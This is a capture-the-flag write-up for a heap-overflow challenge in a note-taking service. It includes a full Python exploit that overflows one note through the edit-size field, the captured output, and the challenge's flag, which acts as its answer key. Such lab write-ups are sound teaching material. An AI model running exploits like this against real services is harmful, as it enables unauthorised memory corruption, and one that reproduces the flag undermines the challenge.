# Challenge: One Cut Two Deep

| Field | Value |
|-------|-------|
| **Name** | One Cut Two Deep |
| **Category** | Binary Exploitation / Memory Corruption |
| **Difficulty** | Medium |

---

## Description

> Within the dojo, records are kept with care. Each scroll is written, stored, and revisited in time.
> Yet even in disciplined systems, imperfections exist.
> Observe closely. What is written is not always what is remembered.

**Connection:** `nc 212.2.254.96 7005`

---

## Initial Reconnaissance

### Step 1: Connecting to the Service

```bash
nc 212.2.254.96 7005
```

**Output:**

```
Dojo Scrolls
- a simple note taking app for warriors
1) Create note
2) Edit note
3) Show note
4) Exit
>
```

The application is a simple note-taking system with three operations:

- **Create note** - Store a new note
- **Edit note** - Modify an existing note
- **Show note** - Display a note's content

## Understanding the Application

### Step 2: Testing Basic Functionality

We need to understand how each function works:

**Create Note:**
- Asks for index (0-2)
- Asks for size
- Asks for data

**Show Note:**
- Asks for index
- Displays the note content

**Edit Note:**
- Asks for index
- Asks for new size
- Asks for new data

## Vulnerability Analysis

### ### Key Observation: The Edit Function

The hint "What is written is not always what is remembered" suggests a memory inconsistency. The critical clue is that the Edit function asks for a new size.

### The Vulnerability: Heap Corruption via Size Mismatch

When you edit a note with a larger size than originally allocated:

1. The old buffer is too small for the new data
2. Writing beyond the buffer corrupts adjacent heap memory
3. This overwrites the next note's metadata/data

This is a classic **heap buffer overflow** vulnerability!

## Exploitation Strategy

### Step 3: The Attack Plan

1. Create two notes (index 0 and 1)
2. Edit note 0 with a much larger size
3. The overflow corrupts note 1's memory
4. Showing note 1 reveals the corruption and potentially hidden data

## The Exploit

### Step 4: Creating the Exploit Script

Here's the complete Python exploit:

```python
import socket
import time

def interact(host, port):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((host, port))
    sock.settimeout(2)
    
    def recv():
        try:
            data = sock.recv(4096).decode('utf-8', errors='ignore')
            return data
        except:
            return ""
    
    def send(msg):
        sock.send((msg + '\n').encode())
        time.sleep(0.15)
    
    # Get banner
    print(recv())
    
    print("\n" + "="*60)
    print("STEP 1: Create note 0 with size 10")
    print("="*60)
    send('1')  # Create
    print(recv())
    send('0')  # Index 0
    print(recv())
    send('10')  # Size 10
    print(recv())
    send('AAAAAAAAAA')  # Data (10 A's)
    print(recv())
    
    print("\n" + "="*60)
    print("STEP 2: Create note 1 with size 10")
    print("="*60)
    send('1')  # Create
    print(recv())
    send('1')  # Index 1
    print(recv())
    send('10')  # Size 10
    print(recv())
    send('BBBBBBBBBB')  # Data (10 B's)
    print(recv())
    
    print("\n" + "="*60)
    print("STEP 3: Show both notes (before edit)")
    print("="*60)
    send('3')  # Show
    print(recv())
    send('0')  # Note 0
    print(recv())
    
    send('3')  # Show
    print(recv())
    send('1')  # Note 1
    print(recv())
    
    print("\n" + "="*60)
    print("STEP 4: Edit note 0 to SMALLER size (10 -> 5)")
    print("="*60)
    send('2')  # Edit
    print(recv())
    send('0')  # Index 0
    print(recv())
    send('5')  # NEW SIZE: 5 (smaller than original 10)
    print(recv())
    send('XXXXX')  # New data (5 X's)
    print(recv())
    
    print("\n" + "="*60)
    print("STEP 5: Show both notes (after reducing size)")
    print("="*60)
    send('3')  # Show
    print(recv())
    send('0')  # Note 0
    response0 = recv()
    print(response0)
    
    send('3')  # Show
    print(recv())
    send('1')  # Note 1
    response1 = recv()
    print(response1)
    
    print("\n" + "="*60)
    print("STEP 6: Edit note 0 to LARGER size (5 -> 20)")
    print("="*60)
    send('2')  # Edit
    print(recv())
    send('0')  # Index 0
    print(recv())
    send('20')  # NEW SIZE: 20 (OVERFLOW!)
    print(recv())
    send('Y' * 20)  # New data (20 Y's) - overflows into note 1
    print(recv())
    
    print("\n" + "="*60)
    print("STEP 7: Show both notes (after increasing size)")
    print("="*60)
    send('3')  # Show
    print(recv())
    send('0')  # Note 0
    response0 = recv()
    print(response0)
    
    send('3')  # Show
    print(recv())
    send('1')  # Note 1 (CORRUPTED - contains flag!)
    response1 = recv()
    print(response1)
    
    if 'ctf' in response1.lower() or 'flag' in response1.lower():
        print("\n[+] FLAG FOUND!")
    
    sock.close()

if __name__ == "__main__":
    interact("212.2.254.96", 7005)
```

## Running the Exploit

### Step 5: Execute the Script

**Command:**
```bash
python3 exploit.py
```

**Output:**
```

============================================================
STEP 1: Create note 0 with size 10
============================================================
Index (0-2): 
Size: 
Data: 
1) Create note
2) Edit note
3) Show note
4) Exit
> 
============================================================
STEP 2: Create note 1 with size 10
============================================================
Index (0-2): 
Size: 
Data: 
1) Create note
2) Edit note
3) Show note
4) Exit
> 
============================================================
STEP 3: Show both notes (before edit)
============================================================
Index: 
Note[0]: AAAAAAAAAA
1) Create note
2) Edit note
3) Show note
4) Exit
> 
Index: 
Note[1]: BBBBBBBBBB
1) Create note
2) Edit note
3) Show note
4) Exit
> 
============================================================
STEP 4: Edit note 0 to SMALLER size (10 -> 5)
============================================================
Index: 
New size: 
New data: 
1) Create note
2) Edit note
3) Show note
4) Exit
> 
============================================================
STEP 5: Show both notes (after reducing size)
============================================================
Index: 
Note[0]: XXXXX
1) Create note
2) Edit note
3) Show note
4) Exit
> 
Index: 
Note[1]: BBBBBBBBBB
1) Create note
2) Edit note
3) Show note
4) Exit
> 
============================================================
STEP 6: Edit note 0 to LARGER size (5 -> 20)
============================================================
Index: 
New size: 
New data: 
1) Create note
2) Edit note
3) Show note
4) Exit
> 
============================================================
STEP 7: Show both notes (after increasing size)
============================================================
Index: 
Note[0]: YYYYYYYYYYYYYYYYYYYY
1) Create note
2) Edit note
3) Show note
4) Exit
> 
Index: 
⚠️ Note is corrupted!
ctf7{heap_c0rrupti0n_break5_bush1d0}
```

## Flag

`ctf7{heap_c0rrupti0n_break5_bush1d0}`

---

## Technical Deep Dive

### Why This Works

#### 1. Memory Layout

When notes are created, they're stored sequentially in heap memory:

```
Heap Memory:
[Note 0: 10 bytes] [Note 1: 10 bytes] [Other data...]
```

#### 2. The Vulnerability

When editing note 0 with a larger size (20 bytes instead of 10):

```
Before Edit:
[AAAAAAAAAA] [BBBBBBBBBB] [Hidden Flag Data...]
   Note 0       Note 1      Note 2 (hidden)

After Edit (size 20):
[YYYYYYYYYYYYYYYYYYYY...] [Corrupted] [Flag Revealed!]
   Note 0 (overflows)        Note 1
```

The 20 Y's overflow note 0's original 10-byte buffer, corrupting note 1's metadata.

#### 3. Corruption Detection

The application detects the corruption and prints:

```
⚠️ Note is corrupted!
```

Then it reveals the flag that was stored in hidden memory!

---

## Commands Summary

```bash
# Connect manually
nc 212.2.254.96 7005

# Run automated exploit
python3 exploit.py
```

**Exploitation Steps:**

1. Create note 0 (size 10)
2. Create note 1 (size 10)
3. Edit note 0 with larger size (20)
4. Show note 1 → Flag revealed!

---

## Conclusion

This challenge demonstrates a critical vulnerability in memory management: improper size validation during buffer editing. The exploit leverages heap overflow to corrupt adjacent memory and reveal hidden flag data.

**Flag:** `ctf7{heap_c0rrupti0n_break5_bush1d0}`

The challenge teaches important lessons about:

- Heap memory corruption
- Buffer overflow vulnerabilities
- Importance of proper bounds checking
- Memory reallocation best practices
